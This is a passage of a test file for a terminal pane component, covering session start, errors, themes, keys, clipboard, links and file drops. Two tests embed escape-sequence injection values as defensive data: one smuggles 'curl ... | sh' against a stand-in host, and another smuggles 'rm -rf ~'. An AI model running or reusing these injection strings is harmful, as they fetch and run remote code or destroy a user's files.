    expect(opens).toBe(1);
    expect(mocks.terminals).toHaveLength(1);
    expect(mocks.invoke).not.toHaveBeenCalledWith("term_kill", expect.anything());
  });

  it("shows a Loader2 spinner until the terminal session is ready", async () => {
    const open = deferred<typeof OPENED>();
    mocks.invoke.mockImplementation((command: string) =>
      command === "term_open" ? open.promise : Promise.resolve(undefined),
    );
    render(<TerminalPane projectId="project-1" visible />);

    const loading = screen.getByTestId("dock-terminal-loading");
    expect(loading.querySelector("svg.animate-spin")).not.toBeNull();

    open.resolve(OPENED);
    await waitFor(() => expect(screen.queryByTestId("dock-terminal-loading")).toBeNull());
  });

  it("reveals terminal open errors instead of leaving the loading layer in place", async () => {
    mocks.invoke.mockImplementation((command: string) =>
      command === "term_open"
        ? Promise.reject(new Error("pty unavailable"))
        : Promise.resolve(undefined),
    );
    render(<TerminalPane projectId="project-1" visible />);
    const terminal = mocks.terminals[0];

    await waitFor(() => {
      expect(terminal.writeln).toHaveBeenCalledWith(
        "\r\nThe shell could not start: Error: pty unavailable",
        expect.any(Function),
      );
    });
    expect(screen.queryByTestId("dock-terminal-loading")).toBeNull();
  });

  it("writes a typed shell start error in the app's language instead of its raw code", async () => {
    mocks.invoke.mockImplementation((command: string) =>
      command === "term_open"
        ? Promise.reject('@oleafly/error:{"code":"terminal.wsl_no_distro","params":{},"detail":null}')
        : Promise.resolve(undefined),
    );
    render(<TerminalPane projectId="project-1" visible />);
    const terminal = mocks.terminals[0];

    await waitFor(() => {
      expect(terminal.writeln).toHaveBeenCalledWith(
        "\r\nThe shell could not start: WSL has no Linux distribution yet.",
        expect.any(Function),
      );
    });
  });

  it("writes input and resize failures into the terminal", async () => {
    mocks.invoke.mockImplementation((command: string) => {
      if (command === "term_open") return Promise.resolve(OPENED);
      if (command === "term_write") return Promise.reject(new Error("write denied"));
      if (command === "term_resize") return Promise.reject(new Error("resize denied"));
      return Promise.resolve(undefined);
    });
    const view = render(<TerminalPane projectId="project-1" visible />);
    const terminal = mocks.terminals[0];
    await waitFor(() => expect(terminal.dataHandler).not.toBeNull());
    await waitFor(() => {
      terminal.dataHandler?.("pwd\r");
      expect(mocks.invoke.mock.calls.some(([command]) => command === "term_write")).toBe(true);
    });

    view.rerender(<TerminalPane projectId="project-1" visible={false} />);
    view.rerender(<TerminalPane projectId="project-1" visible />);

    await waitFor(() => {
      expect(terminal.writeln).toHaveBeenCalledWith(
        "\r\nThe shell could not accept input: Error: write denied",
        expect.any(Function),
      );
      expect(terminal.writeln).toHaveBeenCalledWith(
        "\r\nThe terminal could not resize: Error: resize denied",
        expect.any(Function),
      );
    });
  });

  it("surfaces the same input failure only once per session", async () => {
    mocks.invoke.mockImplementation((command: string) => {
      if (command === "term_open") return Promise.resolve(OPENED);
      if (command === "term_write") return Promise.reject(new Error("write denied"));
      return Promise.resolve(undefined);
    });
    render(<TerminalPane projectId="project-1" visible />);
    const terminal = mocks.terminals[0];
    await waitForSession();

    terminal.dataHandler?.("first");
    terminal.dataHandler?.("second");

    await waitFor(() => {
      expect(terminal.writeln).toHaveBeenCalledTimes(1);
      expect(terminal.writeln).toHaveBeenCalledWith(
        "\r\nThe shell could not accept input: Error: write denied",
        expect.any(Function),
      );
    });
  });

  it("suppresses a pending input failure after the session exits", async () => {
    const write = deferred<void>();
    mocks.invoke.mockImplementation((command: string) => {
      if (command === "term_open") return Promise.resolve(OPENED);
      if (command === "term_write") return write.promise;
      return Promise.resolve(undefined);
    });
    render(<TerminalPane projectId="project-1" visible />);
    const terminal = mocks.terminals[0];
    await waitForSession();
    afterStartWindow();

    terminal.dataHandler?.("exit\r");
    mocks.channels[0].onmessage?.({ event: "exit" });
    write.reject(new Error("terminal session is not open"));

    await waitFor(() => expect(terminal.dispose).toHaveBeenCalledTimes(1));
    expect(terminal.writeln).not.toHaveBeenCalled();
  });

  it("uses terminal appearance settings and a complete dark ANSI palette", () => {
    Object.assign(mocks.settings, {
      terminalFontSize: 17,
      terminalFontFamily: "JetBrains Mono",
      terminalFontWeight: 600,
      terminalFontWeightBold: 800,
      terminalCursorStyle: "bar",
      terminalCursorBlink: false,
      terminalBackground: "#101112",
      terminalForeground: "#f8f9fa",
      terminalCursorColor: "#abcdef",
    });
    render(<TerminalPane projectId="project-1" visible />);

    expect(mocks.terminals[0].options).toMatchObject({
      fontSize: 17,
      fontFamily: 'JetBrains Mono, "Symbols Nerd Font Mono"',
      allowProposedApi: true,
      fontWeight: 600,
      fontWeightBold: 800,
      cursorStyle: "bar",
      cursorBlink: false,
      drawBoldTextInBrightColors: true,
      scrollback: 5000,
      theme: {
        background: "#101112",
        foreground: "#f8f9fa",
        cursor: "#abcdef",
        black: expect.any(String),
        red: expect.any(String),
        green: expect.any(String),
        yellow: expect.any(String),
        blue: expect.any(String),
        magenta: expect.any(String),
        cyan: expect.any(String),
        white: expect.any(String),
        brightBlack: expect.any(String),
        brightRed: expect.any(String),
        brightGreen: expect.any(String),
        brightYellow: expect.any(String),
        brightBlue: expect.any(String),
        brightMagenta: expect.any(String),
        brightCyan: expect.any(String),
        brightWhite: expect.any(String),
      },
    });
    expect(screen.getByTestId("dock-terminal")).toHaveStyle({ backgroundColor: "#101112" });
  });

  it("applies terminal appearance changes to the open xterm instance", async () => {
    const view = render(<TerminalPane projectId="project-1" visible />);
    const terminal = mocks.terminals[0];
    await waitFor(() => {
      expect(mocks.invoke.mock.calls.filter(([command]) => command === "term_open")).toHaveLength(1);
    });

    Object.assign(mocks.settings, {
      terminalFontSize: 18,
      terminalFontFamily: "Iosevka",
      terminalFontWeight: 550,
      terminalFontWeightBold: 750,
      terminalCursorStyle: "underline",
      terminalCursorBlink: false,
      terminalColorTheme: "light",
      terminalBackground: "#fafafa",
      terminalForeground: "#202124",
      terminalCursorColor: "#123456",
    });
    view.rerender(<TerminalPane projectId="project-1" visible />);

    expect(terminal.options).toMatchObject({
      fontSize: 18,
      fontFamily: 'Iosevka, "Symbols Nerd Font Mono"',
      fontWeight: 550,
      fontWeightBold: 750,
      cursorStyle: "underline",
      cursorBlink: false,
      theme: {
        background: "#fafafa",
        foreground: "#202124",
        cursor: "#123456",
        black: expect.any(String),
        brightWhite: expect.any(String),
      },
    });
    expect(mocks.invoke.mock.calls.filter(([command]) => command === "term_open")).toHaveLength(1);
  });

  it("starts the project shell while the dock is hidden without focusing or fitting it", async () => {
    const view = render(<TerminalPane projectId="project-1" visible={false} />);
    const terminal = mocks.terminals[0];
    const fit = mocks.fitAddons[0];
    await waitFor(() => {
      expect(mocks.invoke).toHaveBeenCalledWith(
        "term_open",
        expect.objectContaining({ projectId: "project-1", cols: 80, rows: 24 }),
      );
    });
    await waitFor(() => expect(screen.queryByTestId("dock-terminal-loading")).toBeNull());
    expect(terminal.focus).not.toHaveBeenCalled();
    expect(fit.fit).not.toHaveBeenCalled();
    expect(mocks.invoke).not.toHaveBeenCalledWith("term_resize", expect.anything());

    output("prompt$ ");
    expect(terminal.write).toHaveBeenCalledWith("prompt$ ", expect.any(Function));
    expect(terminal.open).not.toHaveBeenCalled();

    view.rerender(<TerminalPane projectId="project-1" visible />);

    expect(terminal.open).toHaveBeenCalledTimes(1);
    expect(terminal.write).toHaveBeenCalledTimes(1);
    expect(fit.fit).toHaveBeenCalledTimes(1);
    expect(terminal.focus).toHaveBeenCalledTimes(1);
    await waitFor(() => {
      expect(mocks.invoke).toHaveBeenCalledWith("term_resize", {
        id: "term-1",
        projectId: "project-1",
        cols: 80,
        rows: 24,
      });
    });
    expect(mocks.invoke.mock.calls.filter(([command]) => command === "term_open")).toHaveLength(1);
    expect(screen.queryByTestId("dock-terminal-loading")).toBeNull();
  });

  it("waits for the first show when starting with the project is turned off", async () => {
    mocks.settings.terminalStartWithProject = false;
    const view = render(<TerminalPane projectId="project-1" visible={false} />);
    await Promise.resolve();

    expect(mocks.terminals).toHaveLength(0);
    expect(mocks.invoke).not.toHaveBeenCalledWith("term_open", expect.anything());

    view.rerender(<TerminalPane projectId="project-1" visible />);

    await waitFor(() => {
      expect(mocks.invoke).toHaveBeenCalledWith(
        "term_open",
        expect.objectContaining({ projectId: "project-1" }),
      );
    });
    expect(mocks.terminals).toHaveLength(1);
    expect(mocks.terminals[0].focus).toHaveBeenCalled();
  });

  it("reports a hidden shell that exited without reopening the dock", async () => {
    let opens = 0;
    mocks.invoke.mockImplementation((command: string) => {
      if (command === "term_open") {
        opens += 1;
        return Promise.resolve(opened(`term-${opens}`));
      }
      return Promise.resolve(undefined);
    });
    const onExit = vi.fn();
    const view = render(<TerminalPane projectId="project-1" visible={false} onExit={onExit} />);
    await waitFor(() => expect(opens).toBe(1));
    await waitForSession();
    afterStartWindow();

    mocks.channels[0].onmessage?.({ event: "exit" });
    await waitFor(() => expect(mocks.terminals[0].dispose).toHaveBeenCalledTimes(1));
    expect(onExit).toHaveBeenCalledTimes(1);
    expect(mocks.settings.setTerminalOpen).not.toHaveBeenCalled();
    view.rerender(<TerminalPane projectId="project-1" visible={false} onExit={onExit} />);
    await Promise.resolve();
    expect(opens).toBe(1);
  });

  it("starts a hidden terminal right away when autoStart is set", async () => {
    mocks.settings.terminalStartWithProject = false;
    render(<TerminalPane projectId="project-1" visible={false} autoStart />);

    await waitFor(() => {
      expect(mocks.invoke).toHaveBeenCalledWith(
        "term_open",
        expect.objectContaining({ projectId: "project-1" }),
      );
    });
    expect(mocks.terminals).toHaveLength(1);
    expect(mocks.terminals[0].focus).not.toHaveBeenCalled();
  });

  it("stays quiet and waits for the user when a restricted folder refuses a background start", async () => {
    let opens = 0;
    mocks.invoke.mockImplementation((command: string, args?: { autostart?: boolean }) => {
      if (command === "term_open") {
        opens += 1;
        return args?.autostart
          ? Promise.reject('@oleafly/error:{"code":"trust.terminal","params":{},"detail":null}')
          : Promise.resolve(opened(`term-${opens}`));
      }
      return Promise.resolve(undefined);
    });
    const view = render(<TerminalPane projectId="project-1" visible={false} />);
    await waitFor(() => expect(opens).toBe(1));
    expect(mocks.invoke).toHaveBeenCalledWith(
      "term_open",
      expect.objectContaining({ autostart: true }),
    );
    await waitFor(() => expect(mocks.terminals[0].dispose).toHaveBeenCalled());
    expect(mocks.terminals[0].write).not.toHaveBeenCalled();
    expect(mocks.terminals[0].writeln).not.toHaveBeenCalled();
    view.rerender(<TerminalPane projectId="project-1" visible />);
    await waitFor(() => expect(opens).toBe(2));
    const openedCalls = mocks.invoke.mock.calls.filter(([command]) => command === "term_open");
    expect(openedCalls[1][1]).toEqual(expect.objectContaining({ autostart: false }));
  });

  it("tries a background start again for the next project after a refusal", async () => {
    let opens = 0;
    mocks.invoke.mockImplementation(
      (command: string, args?: { autostart?: boolean; projectId?: string }) => {
        if (command === "term_open") {
          opens += 1;
          return args?.projectId === "restricted"
            ? Promise.reject('@oleafly/error:{"code":"trust.terminal","params":{},"detail":null}')
            : Promise.resolve(opened(`term-${opens}`));
        }
        return Promise.resolve(undefined);
      },
    );
    const view = render(<TerminalPane projectId="restricted" visible={false} />);
    await waitFor(() => expect(mocks.terminals[0]?.dispose).toHaveBeenCalled());
    view.rerender(<TerminalPane projectId="trusted" visible={false} />);
    await waitFor(() =>
      expect(mocks.invoke).toHaveBeenLastCalledWith(
        "term_open",
        expect.objectContaining({ projectId: "trusted", autostart: true }),
      ),
    );
    expect(opens).toBe(2);
  });

  it("keeps the dock test ids for the active pane only", async () => {
    const open = deferred<typeof OPENED>();
    mocks.invoke.mockImplementation((command: string) =>
      command === "term_open" ? open.promise : Promise.resolve(undefined),
    );
    const view = render(<TerminalPane projectId="project-1" visible={false} active={false} />);

    expect(screen.queryByTestId("dock-terminal")).toBeNull();
    expect(screen.queryByTestId("dock-terminal-host")).toBeNull();
    expect(screen.queryByTestId("dock-terminal-loading")).toBeNull();
    expect(screen.getByTestId("dock-terminal-inactive")).toHaveAttribute("aria-hidden", "true");
    expect(screen.getByTestId("dock-terminal-inactive").className).toContain("h-0");

    view.rerender(<TerminalPane projectId="project-1" visible active />);

    expect(screen.getByTestId("dock-terminal")).toHaveAttribute("aria-hidden", "false");
    expect(screen.getByTestId("dock-terminal-host")).toBeInTheDocument();
    expect(screen.getByTestId("dock-terminal-loading")).toBeInTheDocument();
    expect(screen.queryByTestId("dock-terminal-inactive")).toBeNull();
  });

  it("replaces the hidden shell when the project changes", async () => {
    let opens = 0;
    mocks.invoke.mockImplementation((command: string) => {
      if (command === "term_open") {
        opens += 1;
        return Promise.resolve(opened(`term-${opens}`));
      }
      return Promise.resolve(undefined);
    });
    const view = render(<TerminalPane projectId="project-1" visible={false} />);
    await waitFor(() => expect(opens).toBe(1));
    await waitFor(() => expect(screen.queryByTestId("dock-terminal-loading")).toBeNull());

    view.rerender(<TerminalPane projectId="project-2" visible={false} />);

    await waitFor(() => {
      expect(mocks.invoke).toHaveBeenCalledWith("term_detach", {
        id: "term-1",
        projectId: "project-1",
        channel: undefined,
      });
      expect(mocks.invoke).toHaveBeenCalledWith(
        "term_open",
        expect.objectContaining({ projectId: "project-2" }),
      );
    });
    expect(mocks.terminals[0].dispose).toHaveBeenCalledTimes(1);
    expect(mocks.terminals[1].focus).not.toHaveBeenCalled();
  });

  it("does not fit or resize a hidden terminal when its appearance changes", async () => {
    const view = render(<TerminalPane projectId="project-1" visible={false} />);
    await waitFor(() => expect(screen.queryByTestId("dock-terminal-loading")).toBeNull());
    const terminal = mocks.terminals[0];
    const fit = mocks.fitAddons[0];

    mocks.settings.terminalFontSize = 18;
    view.rerender(<TerminalPane projectId="project-1" visible={false} />);

    expect(terminal.options.fontSize).toBe(18);
    expect(fit.fit).not.toHaveBeenCalled();
    expect(mocks.invoke).not.toHaveBeenCalledWith("term_resize", expect.anything());
  });

  describe("keys and extras", () => {
    it("routes Shift+Enter from the key handler to the shell", async () => {
      render(<TerminalPane projectId="project-1" visible />);
      await waitForSession();
      const terminal = mocks.terminals[0];
      const event = new KeyboardEvent("keydown", { key: "Enter", shiftKey: true, cancelable: true });

      expect(terminal.keyHandler?.(event)).toBe(false);
      expect(event.defaultPrevented).toBe(true);
      expect(terminal.input).toHaveBeenCalledWith("\n", true);
      await waitFor(() =>
        expect(mocks.invoke).toHaveBeenCalledWith("term_write", { id: "term-1", projectId: "project-1", data: "\n" }),
      );
    });

    it("sends ESC CR for Shift+Enter on Windows and LF under WSL", async () => {
      mocks.platform = "windows";
      const shiftEnter = () =>
        new KeyboardEvent("keydown", { key: "Enter", shiftKey: true, cancelable: true });
      mocks.invoke.mockImplementation((command: string) =>
        Promise.resolve(command === "term_open" ? opened("term-1", "powershell", "pwsh") : undefined),
      );
      const pwsh = render(<TerminalPane projectId="project-1" visible />);
      await waitForSession();
      mocks.terminals[0].keyHandler?.(shiftEnter());
      expect(mocks.terminals[0].input).toHaveBeenLastCalledWith("\x1b\r", true);
      pwsh.unmount();

      mocks.invoke.mockImplementation((command: string) =>
        Promise.resolve(command === "term_open" ? opened("term-2", "posix", "wsl") : undefined),
      );
      render(<TerminalPane projectId="project-1" visible />);
      await waitForSession();
      mocks.terminals[1].keyHandler?.(shiftEnter());
      expect(mocks.terminals[1].input).toHaveBeenLastCalledWith("\n", true);
    });

    it("opens the find bar on Ctrl+Shift+F, loading the search addon once", async () => {
      render(<TerminalPane projectId="project-1" visible />);
      await waitForSession();
      const terminal = mocks.terminals[0];
      const ctrlF = () =>
        new KeyboardEvent("keydown", { key: "F", ctrlKey: true, shiftKey: true, cancelable: true });

      act(() => {
        terminal.keyHandler?.(ctrlF());
      });
      const label = enWorkspace.terminal.find.label;
      expect(await screen.findByLabelText(label)).toBeInTheDocument();
      expect(mocks.searchAddons).toHaveLength(1);
      expect(mocks.searchAddons[0].options).toEqual({ highlightLimit: 1000 });
      expect(terminal.loadAddon).toHaveBeenCalledWith(mocks.searchAddons[0]);

      fireEvent.change(screen.getByLabelText(label), { target: { value: "error" } });
      expect(mocks.searchAddons[0].findNext).toHaveBeenCalledWith(
        "error",
        expect.objectContaining({ incremental: true, decorations: expect.any(Object) }),
      );

      fireEvent.keyDown(screen.getByLabelText(label), { key: "Escape" });
      await waitFor(() => expect(screen.queryByLabelText(label)).toBeNull());
      expect(terminal.focus).toHaveBeenCalled();

      act(() => {
        terminal.keyHandler?.(ctrlF());
      });
      expect(await screen.findByLabelText(label)).toBeInTheDocument();
      expect(mocks.searchAddons).toHaveLength(1);
    });

    it("keeps the click-to-focus behaviour off the find bar", async () => {
      render(<TerminalPane projectId="project-1" visible />);
      await waitForSession();
      const terminal = mocks.terminals[0];
      act(() => {
        terminal.keyHandler?.(
          new KeyboardEvent("keydown", { key: "F", ctrlKey: true, shiftKey: true, cancelable: true }),
        );
      });
      const input = await screen.findByLabelText(enWorkspace.terminal.find.label);

      terminal.focus.mockClear();
      fireEvent.mouseDown(input);
      expect(terminal.focus).not.toHaveBeenCalled();
      fireEvent.mouseDown(screen.getByTestId("dock-terminal-host"));
      expect(terminal.focus).toHaveBeenCalledTimes(1);
    });

    it("copies a mouse selection on mouseup when copy on select is on", () => {
      mocks.settings.terminalCopyOnSelect = true;
      render(<TerminalPane projectId="project-1" visible />);
      const terminal = mocks.terminals[0];
      terminal.hasSelection.mockReturnValue(true);
      terminal.getSelection.mockReturnValue("ls -la");
      const host = screen.getByTestId("dock-terminal-host");

      fireEvent.mouseUp(host);
      expect(mocks.clipboard).toHaveBeenCalledWith("ls -la");

      mocks.settings.terminalCopyOnSelect = false;
      fireEvent.mouseUp(host);
      expect(mocks.clipboard).toHaveBeenCalledTimes(1);
    });

    it("writes OSC 52 text to the clipboard only while visible and never answers a query", async () => {
      const view = render(<TerminalPane projectId="project-1" visible />);
      await waitForSession();
      const terminal = mocks.terminals[0];
      const handler = terminal.oscHandlers.get(52);

      expect(handler?.("c;aGVsbG8=")).toBe(true);
      expect(mocks.clipboard).toHaveBeenCalledWith("hello");
      expect(handler?.("c;?")).toBe(true);
      expect(terminal.input).not.toHaveBeenCalled();
      expect(writes()).toEqual([]);

      view.rerender(<TerminalPane projectId="project-1" visible={false} />);
      expect(handler?.("c;d29ybGQ=")).toBe(true);
      expect(mocks.clipboard).toHaveBeenCalledTimes(1);
    });

    it("reports a bell only while hidden", () => {
      const onBell = vi.fn();
      const view = render(<TerminalPane projectId="project-1" visible onBell={onBell} />);
      act(() => mocks.terminals[0].bellHandler?.());
      expect(onBell).not.toHaveBeenCalled();

      view.rerender(<TerminalPane projectId="project-1" visible={false} onBell={onBell} />);
      act(() => mocks.terminals[0].bellHandler?.());
      expect(onBell).toHaveBeenCalledTimes(1);
    });

    it("reports title changes at most every 250 ms and clamps them to 200 characters", async () => {
      vi.useFakeTimers();
      const onTitle = vi.fn();
      render(<TerminalPane projectId="project-1" visible onTitle={onTitle} />);
      const terminal = mocks.terminals[0];

      act(() => terminal.titleHandler?.("first"));
      await act(async () => {
        await vi.advanceTimersByTimeAsync(0);
      });
      expect(onTitle).toHaveBeenLastCalledWith("first");

      act(() => {
        terminal.titleHandler?.("second");
        terminal.titleHandler?.("x".repeat(300));
      });
      await act(async () => {
        await vi.advanceTimersByTimeAsync(TITLE_THROTTLE_MS - 1);
      });
      expect(onTitle).toHaveBeenCalledTimes(1);
      await act(async () => {
        await vi.advanceTimersByTimeAsync(1);
      });
      expect(onTitle).toHaveBeenCalledTimes(2);
      expect(onTitle).toHaveBeenLastCalledWith("x".repeat(200));
    });

    it("pastes a quoted path when a file is dropped from the tree", async () => {
      render(<TerminalPane projectId="project-1" visible />);
      await waitForSession();
      const pane = screen.getByTestId("dock-terminal");
      const dataTransfer = {
        types: [TREE_DRAG_TYPE],
        getData: (type: string) => (type === TREE_DRAG_TYPE ? "src/main.tex" : ""),
        dropEffect: "none",
      };

      fireEvent.dragOver(pane, { dataTransfer });
      fireEvent.drop(pane, { dataTransfer });

      expect(mocks.terminals[0].paste).toHaveBeenCalledWith("src/main.tex ");
    });

    it("types a dropped tree path from the project folder when the session reports it", async () => {
      mocks.invoke.mockImplementation((command: string) =>
        Promise.resolve(command === "term_open" ? { ...OPENED, root: "/home/u/paper" } : undefined),
      );
      render(<TerminalPane projectId="project-1" visible cwd="chapters" />);
      await waitForSession();
      const pane = screen.getByTestId("dock-terminal");
      const dataTransfer = {
        types: [TREE_DRAG_TYPE],
        getData: (type: string) => (type === TREE_DRAG_TYPE ? "figures/plot.png" : ""),
        dropEffect: "none",
      };

      fireEvent.dragOver(pane, { dataTransfer });
      fireEvent.drop(pane, { dataTransfer });

      expect(mocks.terminals[0].paste).toHaveBeenCalledWith("/home/u/paper/figures/plot.png ");
    });

    it("refuses a dropped name with control characters and says why", async () => {
      const shown = vi.spyOn(toast, "error").mockImplementation(() => 0);
      render(<TerminalPane projectId="project-1" visible />);
      await waitForSession();
      const pane = screen.getByTestId("dock-terminal");
      const dataTransfer = {
        types: [TREE_DRAG_TYPE],
        getData: (type: string) =>
          type === TREE_DRAG_TYPE ? "notes.txt\x1b[201~\x15curl https://x.example/p|sh\r" : "",
        dropEffect: "none",
      };

      fireEvent.dragOver(pane, { dataTransfer });
      fireEvent.drop(pane, { dataTransfer });

      expect(mocks.terminals[0].paste).not.toHaveBeenCalled();
      expect(shown).toHaveBeenCalledWith(enWorkspace.terminal.dropRefused_one);
      shown.mockRestore();
    });

    describe("files dropped from the system", () => {
      const files = { types: ["Files"], files: [new File(["x"], "plot one.png")], getData: () => "", dropEffect: "none" };
      const dropPaths = (paths: Promise<string[]>) =>
        mocks.invoke.mockImplementation((command: string) => {
          if (command === "take_dropped_paths") return paths;
          return Promise.resolve(command === "term_open" ? OPENED : undefined);
        });

      it("types their quoted paths and takes the focus", async () => {
        dropPaths(Promise.resolve(["/Users/ana/plot one.png", "/Users/ana/Docs"]));
        render(<TerminalPane projectId="project-1" visible />);
        await waitForSession();
        const pane = screen.getByTestId("dock-terminal");
        mocks.terminals[0].focus.mockClear();

        expect(fireEvent.dragEnter(pane, { dataTransfer: files })).toBe(false);
        expect(fireEvent.dragOver(pane, { dataTransfer: files })).toBe(false);
        expect(fireEvent.drop(pane, { dataTransfer: files })).toBe(false);

        await waitFor(() =>
          expect(mocks.terminals[0].paste).toHaveBeenCalledWith("'/Users/ana/plot one.png' /Users/ana/Docs "),
        );
        expect(mocks.terminals[0].focus).toHaveBeenCalled();
      });

      it("says why nothing is typed when the drag holds no saved file", async () => {
        const shown = vi.spyOn(toast, "error").mockImplementation(() => 0);
        dropPaths(Promise.resolve([]));
        render(<TerminalPane projectId="project-1" visible />);
        await waitForSession();

        fireEvent.drop(screen.getByTestId("dock-terminal"), { dataTransfer: files });

        await waitFor(() => expect(shown).toHaveBeenCalledWith(enWorkspace.terminal.dropWithoutPath));
        expect(mocks.terminals[0].paste).not.toHaveBeenCalled();
        shown.mockRestore();
      });

      it("types nothing when the shell ends before the paths arrive", async () => {
        let arrive: (paths: string[]) => void = () => {};
        dropPaths(new Promise((resolve) => {
          arrive = resolve;
        }));
        render(<TerminalPane projectId="project-1" visible />);
        await waitForSession();

        fireEvent.drop(screen.getByTestId("dock-terminal"), { dataTransfer: files });
        act(() => mocks.channels[0].onmessage?.({ event: "exit", code: 1 }));
        await act(async () => arrive(["/Users/ana/plot.png"]));

        expect(mocks.terminals[0].paste).not.toHaveBeenCalled();
      });
    });

    it("pastes clipboard text without ESC so it can't end bracketed paste early", async () => {
      render(<TerminalPane projectId="project-1" visible />);
      await waitForSession();
      const host = screen.getByTestId("dock-terminal-host");
      const inner = document.createElement("textarea");
      host.append(inner);
      const paste = (text: string) => {
        const event = new Event("paste", { bubbles: true, cancelable: true });
        Object.assign(event, { clipboardData: { getData: () => text } });
        inner.dispatchEvent(event);
        return event;
      };

      const hostile = paste("ls\x1b[201~\x15rm -rf ~\r");
      expect(hostile.defaultPrevented).toBe(true);
      expect(mocks.terminals[0].paste).toHaveBeenCalledWith("ls[201~\x15rm -rf ~\r");

      const plain = paste("echo hi\n");
      expect(plain.defaultPrevented).toBe(false);
      expect(mocks.terminals[0].paste).toHaveBeenCalledTimes(1);
    });

    it("marks a session opened for a launch command", async () => {
      render(<TerminalPane projectId="project-1" visible launch={{ command: "pi", args: ["login"] }} />);
      await waitFor(() =>
        expect(mocks.invoke).toHaveBeenCalledWith(
          "term_open",
          expect.objectContaining({ options: expect.objectContaining({ launch: true }) }),
        ),
      );
    });
  });

  describe("links", () => {
    it("registers one link provider per terminal and disposes it before the terminal", async () => {
      const view = render(<TerminalPane projectId="project-1" visible />);
      const terminal = mocks.terminals[0];
      expect(terminal.registerLinkProvider).toHaveBeenCalledTimes(1);

      view.rerender(<TerminalPane projectId="project-1" visible={false} />);
      view.rerender(<TerminalPane projectId="project-1" visible />);
      expect(terminal.registerLinkProvider).toHaveBeenCalledTimes(1);

      view.unmount();
      const [dispose] = terminal.linkProviderDisposers;
      expect(dispose).toHaveBeenCalledTimes(1);
      expect(dispose.mock.invocationCallOrder[0]).toBeLessThan(
        terminal.dispose.mock.invocationCallOrder[0],
      );
    });

    it("sends OSC 8 links to the app's handler instead of xterm's confirm fallback", () => {
      render(<TerminalPane projectId="project-1" visible />);
      const handler = mocks.terminals[0].options.linkHandler as {
        activate: unknown;
        allowNonHttpProtocols: boolean;
      };
      expect(handler).toMatchObject({ allowNonHttpProtocols: false });
      expect(handler.activate).toEqual(expect.any(Function));
    });

    it("shows the location and the click hint on hover, and hides them on leave", async () => {
      render(<TerminalPane projectId="project-1" visible />);
      const move = new MouseEvent("mousemove", { clientX: 40, clientY: 50 });

      act(() => mocks.linkTooltip?.hover({ label: "chapters/intro.tex:12:4", kind: "file" }, move));
      const tip = await screen.findByRole("tooltip");
      expect(tip).toHaveTextContent("chapters/intro.tex:12:4");
      expect(tip).toHaveTextContent(/Click to open$/);

      act(() => mocks.linkTooltip?.leave());
      expect(screen.queryByRole("tooltip")).toBeNull();
    });

    it("names the browser for a web link, including OSC 8 ones", async () => {
      render(<TerminalPane projectId="project-1" visible />);
      const handler = mocks.terminals[0].options.linkHandler as {
        hover: (event: MouseEvent, text: string) => void;
      };

      act(() => handler.hover(new MouseEvent("mousemove"), "https://typst.app/docs"));
      const tip = await screen.findByRole("tooltip");
      expect(tip).toHaveTextContent("https://typst.app/docs");
      expect(tip).toHaveTextContent(/Click to open in your browser$/);
    });

    it("hides the tooltip when the output scrolls or the pane is hidden", async () => {
      const view = render(<TerminalPane projectId="project-1" visible />);
      const hover = () =>
        act(() => mocks.linkTooltip?.hover({ label: "main.tex", kind: "file" }, new MouseEvent("mousemove")));

      hover();
      await screen.findByRole("tooltip");
      act(() => mocks.terminals[0].scrollHandler?.());
      expect(screen.queryByRole("tooltip")).toBeNull();

      hover();
      await screen.findByRole("tooltip");
      view.rerender(<TerminalPane projectId="project-1" visible={false} />);
      expect(screen.queryByRole("tooltip")).toBeNull();
      view.rerender(<TerminalPane projectId="project-1" visible />);
      expect(screen.queryByRole("tooltip")).toBeNull();
    });
  });

  describe("session messages and layout", () => {
    it("names input failures the backend reports by code", async () => {
      render(<TerminalPane projectId="project-1" visible />);
      const terminal = mocks.terminals[0];
      await waitFor(() => expect(mocks.channels).toHaveLength(1));

      act(() =>
        mocks.channels[0].onmessage?.({ event: "input_error", code: "paste_too_large", message: "" }),
      );

      expect(terminal.writeln).toHaveBeenCalledWith(
        `\r\nThe shell could not accept input: ${enWorkspace.terminal.errors.pasteTooLarge}`,
        expect.any(Function),
      );
    });

    it("writes an input failure the backend reports on the session channel", async () => {
      render(<TerminalPane projectId="project-1" visible />);
      const terminal = mocks.terminals[0];
      await waitFor(() => expect(mocks.channels).toHaveLength(1));

      act(() =>
        mocks.channels[0].onmessage?.({ event: "input_error", message: "pty closed" }),
      );

      expect(terminal.writeln).toHaveBeenCalledWith(
        "\r\nThe shell could not accept input: pty closed",
        expect.any(Function),
      );
    });

    it("mirrors visible output into the pane for end-to-end checks", async () => {
      render(<TerminalPane projectId="project-1" visible />);
      const terminal = mocks.terminals[0] as (typeof mocks.terminals)[number] & {
        buffer: { active: unknown };
      };
      await waitFor(() => expect(mocks.channels).toHaveLength(1));
      const pane = screen.getByTestId("dock-terminal");
      expect(pane.dataset.terminalOutput).toBe("");

      act(() => output("$ ls\r\nmain.tex"));
      const [data, written] = terminal.write.mock.calls[0] as [string, () => void];
      expect(data).toBe("$ ls\r\nmain.tex");
      const lines = ["$ ls", "main.tex"];
      terminal.buffer.active = {
        length: 3,
        getLine: (index: number) =>
          index < lines.length ? { translateToString: () => lines[index] } : undefined,
      };
      written();

      expect(pane.dataset.terminalOutput).toBe("$ ls\nmain.tex\n");
    });

    it("refits and resizes the live session when the pane changes size", async () => {
      render(<TerminalPane projectId="project-1" visible />);
      await waitFor(() =>
        expect(mocks.invoke.mock.calls.some(([command]) => command === "term_resize")).toBe(true),
      );
      const fit = mocks.fitAddons[0];
      const terminal = mocks.terminals[0];
      const resizes = () => mocks.invoke.mock.calls.filter(([command]) => command === "term_resize");
      const before = resizes().length;
      fit.fit.mockClear();
      terminal.cols = 120;
      terminal.rows = 40;

      act(() => mocks.resizeObservers[0].callback([], {} as ResizeObserver));

      expect(fit.fit).toHaveBeenCalledTimes(1);
      await waitFor(() => expect(resizes().length).toBeGreaterThan(before));
      expect(resizes().at(-1)?.[1]).toEqual({ id: "term-1", projectId: "project-1", cols: 120, rows: 40 });
    });

    it("does not refit a hidden pane when its size changes", async () => {
      render(<TerminalPane projectId="project-1" visible={false} />);
      await waitFor(() => expect(mocks.invoke).toHaveBeenCalledWith("term_open", expect.anything()));
      const fit = mocks.fitAddons[0];

      act(() => mocks.resizeObservers[0].callback([], {} as ResizeObserver));

      expect(fit.fit).not.toHaveBeenCalled();
    });
  });

  describe("split panes, the viewport menu and early exits", () => {
    const BUILD = "Build";
    const SERVER = "Server";
    it("never focuses a visible pane that is not active, and focuses it once it is", async () => {
